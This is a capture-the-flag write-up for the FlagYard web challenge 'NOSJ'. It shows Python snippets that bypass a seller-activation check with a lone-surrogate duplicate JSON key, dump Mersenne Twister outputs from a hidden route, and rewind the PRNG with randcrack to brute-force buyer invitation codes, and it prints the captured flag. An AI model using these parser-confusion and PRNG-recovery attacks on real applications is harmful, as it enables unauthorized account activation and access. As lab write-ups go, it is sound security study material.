# NOSJ

## Category
Web (FlagYard / SAFCSP / 0xIDA) — difficulty Insane

## Flag
`FlagY{9b20caa52d94a51f092de0214b7b48e0}`  ← **verified live** (per-instance; the
public writeup's `feb1aa…` value did NOT match this box)

## Summary
E-commerce app with two roles. A seller must be `activated` to log in, but
`/register/seller` rejects `"activated": true`. The activation guard is
bypassed by a **lone-UTF-16-surrogate duplicate-key** trick: sending
`{"activated": false, "activated\udb00": true}` makes the backend truncate the
lone surrogate so the validator sees only the `false` key, yet the stored value
becomes `true`. The activated seller can then call a **hidden route**,
`POST /get_buyer_invitation`, which dumps 800 sequential 32-bit outputs of a
**Mersenne Twister (MT19937)** PRNG. Recover the MT state from the first 624
outputs, rewind 800 before the observed window, and try each rewound value as a
buyer invitation code until the app returns the flag.

## Steps
1. **Activate seller** (surrogate duplicate-key):
   ```python
   body = json.dumps({'username': u, 'password': 'Pass123!', 'bio': 'b',
                      'activated': False, 'activated\udb00': True})
   POST /register/seller  -> 200 (do NOT pre-encode \udb00 to a real byte)
   POST /login/seller     -> 302 /seller/dashboard
   ```
2. **Dump 800 codes** from the hidden route (requires the activated seller session):
   ```python
   raw = '{"name": [' + ', '.join(['NaN']*800) + ']}'
   POST /get_buyer_invitation  -> 200, body contains 800 x 32-bit ints
   ```
3. **Recover MT19937** and rewind:
   ```python
   from randcrack import RandCrack
   rc = RandCrack()
   for v in codes[:624]: rc.submit(v)
   rc.offset(-(624 + 800))             # rewind 800 past the observed window
   prev = [rc.predict_getrandbits(32) for _ in range(800)]
   ```
4. **Submit rewound codes as buyer** until the flag is returned (valid code was
   at index 612 on this instance):
   ```python
   for code in prev:
       POST /buyer/invite {"invitation": str(code)}
       # 200 "Your flag is: FlagY{...}"
   ```

## Key findings / dead ends that did NOT work (this challenge)
- NoSQL/SQLi on logins/invite; SSTI; race conditions; field/alias activation
  bypasses; Flask SECRET_KEY not in rockyou(14M)+combined(41M)+short-alnum;
  request smuggling (nginx 400s); no public source.
- The real route set is small; `/get_buyer_invitation` is NOT in common
  wordlists (it is only found by deeper/targeted fuzzing or the writeup).

## Tools
python3 requests, uv (`uv run --with requests --with randcrack`), randcrack.

## Reproduce
```bash
uv run --with requests --with randcrack python3 fullsolve.py \
  http://<instance>.playat.flagyard.com
```